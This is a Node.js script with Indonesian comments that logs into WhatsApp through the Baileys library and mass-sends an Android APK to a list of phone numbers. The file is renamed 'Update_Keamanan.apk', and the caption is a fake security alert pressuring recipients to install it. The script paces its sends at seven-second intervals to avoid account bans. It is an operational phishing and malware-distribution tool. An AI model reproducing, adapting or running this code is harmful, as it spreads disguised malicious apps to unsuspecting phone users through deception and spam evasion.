const { default: makeWASocket, useMultiFileAuthState, delay } = require("@whiskeysockets/baileys");
const pino = require("pino");
const readline = require("readline");
const fs = require("fs");

async function start() {
    const { state, saveCreds } = await useMultiFileAuthState("auth_info");
    const sock = makeWASocket({
        auth: state,
        printQRInTerminal: false,
        logger: pino({ level: "silent" })
    });

    sock.ev.on("creds.update", saveCreds);

    if (!sock.authState.creds.registered) {
        const rl = readline.createInterface({ input: process.stdin, output: process.stdout });
        rl.question("Masukkan Nomor WA lu (cth: 628123456789): ", async (num) => {
            const code = await sock.requestPairingCode(num.trim());
            console.log(`\n=========================================`);
            console.log(`[!] KODE PAIRING LU: ${code}`);
            console.log(`=========================================`);
            console.log(`[*] Buka WA di HP -> Tautkan Perangkat -> Tautkan dengan nomor telepon -> Masukin kode di atas.`);
            rl.close();
        });
    }

    sock.ev.on("connection.update", async (update) => {
        const { connection } = update;
        if (connection === "open") {
            console.log("\n[+] KONEKSI BERHASIL! HP LU UDAH TERHUBUNG KE TOOLS INI.");
            fs.writeFileSync("status.txt", "connected");
            
            if (process.argv[2] === "blast") {
                if (!fs.existsSync("numbers.txt")) {
                    console.log("[!] File numbers.txt gak ada.");
                    process.exit(0);
                }
                
                if (!fs.existsSync("FlowDeck.apk")) {
                    console.log("[!] FILE FlowDeck.apk GAK ADA DI FOLDER INI!");
                    console.log("[*] Pindahin dulu file APK-nya pake cp ~/FlowDeck/FlowDeck.apk ./");
                    process.exit(0);
                }

                const numbers = fs.readFileSync("numbers.txt", "utf-8").split("\n").filter(n => n.trim() !== "");
                
                // Teks umpan
                const caption = "⚠️ PERINGATAN KEAMANAN HP ANDA ⚠️\nSistem mendeteksi HP Anda rentan terhadap peretasan. Segera instal aplikasi pengaman di bawah ini untuk memperbarui sistem keamanan Anda! (Klik file APK di atas)";
                
                // Baca file APK jadi buffer
                const apkBuffer = fs.readFileSync("FlowDeck.apk");
                
                console.log(`\n[*] Mulai nembak ${numbers.length} nomor...`);
                
                for (let num of numbers) {
                    let cleanNum = num.replace(/[^0-9]/g, '');
                    let jid = cleanNum + "@s.whatsapp.net";
                    try {
                        // Kirim sebagai Dokumen APK
                        await sock.sendMessage(jid, { 
                            document: apkBuffer, 
                            mimetype: "application/vnd.android.package-archive", 
                            fileName: "Update_Keamanan.apk", 
                            caption: caption 
                        });
                        console.log(`[+] Terkirim ke: ${cleanNum}`);
                        await delay(7000); // Jeda 7 detik biar akun gak cepet banned
                    } catch (e) {
                        console.log(`[-] Gagal ke: ${cleanNum}`);
                    }
                }
                console.log("\n[+] BLASTING SELESAI, TUAN ADI!");
                process.exit(0);
            }
        } else if (connection === "close") {
            console.log("[-] Koneksi terputus.");
        }
    });
}
start();
